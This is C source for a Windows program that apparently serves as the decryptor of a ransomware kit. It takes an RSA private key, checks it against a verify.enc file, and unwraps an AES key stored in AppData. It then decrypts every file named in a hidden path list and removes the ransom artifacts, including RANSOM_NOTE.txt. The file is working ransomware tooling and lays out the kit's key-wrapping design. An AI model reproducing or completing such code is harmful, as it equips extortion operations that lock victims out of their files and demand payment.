#include "decrypt.h"
#include "files.h"
#include "common.h"
#include <shlobj.h>
#include <io.h>

static void free_paths(char **paths, size_t count) {
    if (!paths)
        return;
    for (size_t i = 0; i < count; i++)
        free(paths[i]);
    free(paths);
}

static int path_in_list(char **list, size_t count, const char *path) {
    for (size_t i = 0; i < count; i++) {
        if (list[i] && strcmp(list[i], path) == 0)
            return 1;
    }
    return 0;
}

static int read_lines(const char *path, char ***out, size_t *out_count) {
    *out = NULL;
    *out_count = 0;
    FILE *file = fopen(path, "r");
    if (!file) {
        if (GetFileAttributesA(path) == INVALID_FILE_ATTRIBUTES &&
            (GetLastError() == ERROR_FILE_NOT_FOUND || GetLastError() == ERROR_PATH_NOT_FOUND))
            return ERR_SUCCESS;
        return ERR_FILE_OPEN;
    }
    char **lines = NULL;
    size_t count = 0;
    size_t capacity = 0;
    char line[MAX_PATH + 2];
    while (fgets(line, sizeof(line), file)) {
        char *entry = strtok(line, "\r\n");
        if (!entry || !*entry)
            continue;
        if (count == capacity) {
            size_t new_capacity = capacity ? capacity * 2 : 64;
            char **new_lines = realloc(lines, new_capacity * sizeof(char*));
            if (!new_lines) {
                fclose(file);
                free_paths(lines, count);
                return ERR_MEMORY_ALLOC;
            }
            lines = new_lines;
            capacity = new_capacity;
        }
        lines[count] = _strdup(entry);
        if (!lines[count]) {
            fclose(file);
            free_paths(lines, count);
            return ERR_MEMORY_ALLOC;
        }
        count++;
    }
    int read_err = ferror(file);
    fclose(file);
    if (read_err) {
        free_paths(lines, count);
        return ERR_GENERAL;
    }
    *out = lines;
    *out_count = count;
    return ERR_SUCCESS;
}

static int append_done(const char *done_path, const char *path) {
    FILE *file = fopen(done_path, "ab");
    if (!file)
        return ERR_FILE_OPEN;
    int written = fprintf(file, "%s\n", path);
    int flush_err = fflush(file);
    int commit_err = _commit(_fileno(file));
    int close_err = fclose(file);
    if (written < 0 || (size_t)written != strlen(path) + 1 || flush_err != 0 || commit_err != 0 || close_err != 0)
        return ERR_GENERAL;
    return ERR_SUCCESS;
}

int main(int argc, char *argv[]) {
    (void)argc;
    (void)argv;
    char privkey_hex[PRIVKEY_BUFFER_SIZE] = {0};
    printf("Key: ");
    if (!fgets(privkey_hex, sizeof(privkey_hex), stdin)) {
        printf("Failed to read input\n");
        return 1;
    }
    size_t len = strlen(privkey_hex);
    if (len == sizeof(privkey_hex) - 1 && privkey_hex[len - 1] != '\n') {
        printf("Input too long\n");
        zero_memory(privkey_hex, sizeof(privkey_hex));
        return 1;
    }
    while (len > 0 && (privkey_hex[len - 1] == '\n' || privkey_hex[len - 1] == '\r' ||
                       privkey_hex[len - 1] == ' ' || privkey_hex[len - 1] == '\t'))
        privkey_hex[--len] = '\0';
    BCRYPT_KEY_HANDLE h_key = import_rsa_private_key(privkey_hex);
    zero_memory(privkey_hex, sizeof(privkey_hex));
    if (!h_key) {
        printf("Failed to import RSA private key\n");
        return 1;
    }
    char appdata_path[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appdata_path) != S_OK) {
        printf("Failed to get AppData path\n");
        BCryptDestroyKey(h_key);
        return 1;
    }
    char verify_path[MAX_PATH] = {0};
    if (_snprintf_s(verify_path, sizeof(verify_path), _TRUNCATE, "%s\\verify.enc", appdata_path) == -1) {
        BCryptDestroyKey(h_key);
        return 1;
    }
    size_t encrypted_verify_len;
    unsigned char *encrypted_verify_data = read_binary_file(verify_path, &encrypted_verify_len);
    if (!encrypted_verify_data) {
        printf("Failed to read verify.enc\n");
        BCryptDestroyKey(h_key);
        return 1;
    }
    const char *verify_string = "This key is valid";
    size_t verify_len = strlen(verify_string);
    unsigned char decrypted_verify[256] = {0};
    size_t decrypted_len = sizeof(decrypted_verify);
    if (rsa_decrypt(encrypted_verify_data, encrypted_verify_len, h_key, decrypted_verify, &decrypted_len) != ERR_SUCCESS) {
        printf("Failed to decrypt verification string\n");
        free(encrypted_verify_data);
        zero_memory(decrypted_verify, sizeof(decrypted_verify));
        BCryptDestroyKey(h_key);
        return 1;
    }
    free(encrypted_verify_data);
    if (decrypted_len != verify_len || memcmp(decrypted_verify, verify_string, verify_len) != 0) {
        printf("Invalid decryption key\n");
        zero_memory(decrypted_verify, sizeof(decrypted_verify));
        BCryptDestroyKey(h_key);
        return 1;
    }
    zero_memory(decrypted_verify, sizeof(decrypted_verify));
    char key_path[MAX_PATH] = {0};
    if (_snprintf_s(key_path, sizeof(key_path), _TRUNCATE, "%s\\key.enc", appdata_path) == -1) {
        BCryptDestroyKey(h_key);
        return 1;
    }
    size_t encrypted_key_len;
    unsigned char *encrypted_key_data = read_binary_file(key_path, &encrypted_key_len);
    if (!encrypted_key_data) {
        printf("Failed to open key.enc\n");
        BCryptDestroyKey(h_key);
        return 1;
    }
    unsigned char decrypted_aes[256] = {0};
    size_t decrypted_aes_len = sizeof(decrypted_aes);
    if (rsa_decrypt(encrypted_key_data, encrypted_key_len, h_key, decrypted_aes, &decrypted_aes_len) != ERR_SUCCESS) {
        printf("Failed to decrypt AES key\n");
        free(encrypted_key_data);
        zero_memory(decrypted_aes, sizeof(decrypted_aes));
        BCryptDestroyKey(h_key);
        return 1;
    }
    free(encrypted_key_data);
    if (decrypted_aes_len != AES_KEY_SIZE) {
        printf("Invalid AES key length\n");
        zero_memory(decrypted_aes, sizeof(decrypted_aes));
        BCryptDestroyKey(h_key);
        return 1;
    }
    unsigned char aes_key[AES_KEY_SIZE] = {0};
    memcpy(aes_key, decrypted_aes, AES_KEY_SIZE);
    zero_memory(decrypted_aes, sizeof(decrypted_aes));
    char paths_path[MAX_PATH] = {0};
    char done_path[MAX_PATH] = {0};
    if (_snprintf_s(paths_path, sizeof(paths_path), _TRUNCATE, "%s\\.paths.txt", appdata_path) == -1 ||
        _snprintf_s(done_path, sizeof(done_path), _TRUNCATE, "%s\\.paths.done", appdata_path) == -1) {
        zero_memory(aes_key, sizeof(aes_key));
        BCryptDestroyKey(h_key);
        return 1;
    }
    char **paths = NULL;
    char **done = NULL;
    size_t count = 0;
    size_t done_count = 0;
    if (read_lines(paths_path, &paths, &count) != ERR_SUCCESS) {
        printf("Failed to read .paths.txt\n");
        zero_memory(aes_key, sizeof(aes_key));
        BCryptDestroyKey(h_key);
        return 1;
    }
    if (read_lines(done_path, &done, &done_count) != ERR_SUCCESS) {
        printf("Failed to read .paths.done\n");
        free_paths(paths, count);
        zero_memory(aes_key, sizeof(aes_key));
        BCryptDestroyKey(h_key);
        return 1;
    }
    if (count == 0) {
        printf("No files listed in .paths.txt\n");
        free_paths(paths, count);
        free_paths(done, done_count);
        zero_memory(aes_key, sizeof(aes_key));
        BCryptDestroyKey(h_key);
        return 1;
    }
    int any_fail = 0;
    for (size_t i = 0; i < count; i++) {
        if (path_in_list(done, done_count, paths[i])) {
            free(paths[i]);
            paths[i] = NULL;
            continue;
        }
        if (decrypt_file_aes_cbc(paths[i], aes_key) != ERR_SUCCESS) {
            any_fail = 1;
        } else {
            if (append_done(done_path, paths[i]) != ERR_SUCCESS) {
                printf("Failed to record progress for %s\n", paths[i]);
                any_fail = 1;
            }
            free(paths[i]);
            paths[i] = NULL;
        }
    }
    zero_memory(aes_key, sizeof(aes_key));
    BCryptDestroyKey(h_key);
    free_paths(paths, count);
    free_paths(done, done_count);
    if (any_fail) {
        printf("Some files failed to decrypt\n");
        return 1;
    }
    printf("System decrypted successfully\n");
    if (!DeleteFileA(paths_path))
        printf("Warning: failed to remove .paths.txt\n");
    if (!DeleteFileA(done_path))
        printf("Warning: failed to remove .paths.done\n");
    if (!DeleteFileA(key_path))
        printf("Warning: failed to remove key.enc\n");
    if (!DeleteFileA(verify_path))
        printf("Warning: failed to remove verify.enc\n");
    char desktop_path[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_DESKTOPDIRECTORY, NULL, 0, desktop_path) == S_OK) {
        char note_path[MAX_PATH] = {0};
        if (_snprintf_s(note_path, sizeof(note_path), _TRUNCATE, "%s\\RANSOM_NOTE.txt", desktop_path) != -1 &&
            !DeleteFileA(note_path))
            printf("Warning: failed to remove RANSOM_NOTE.txt\n");
    }
    return 0;
}
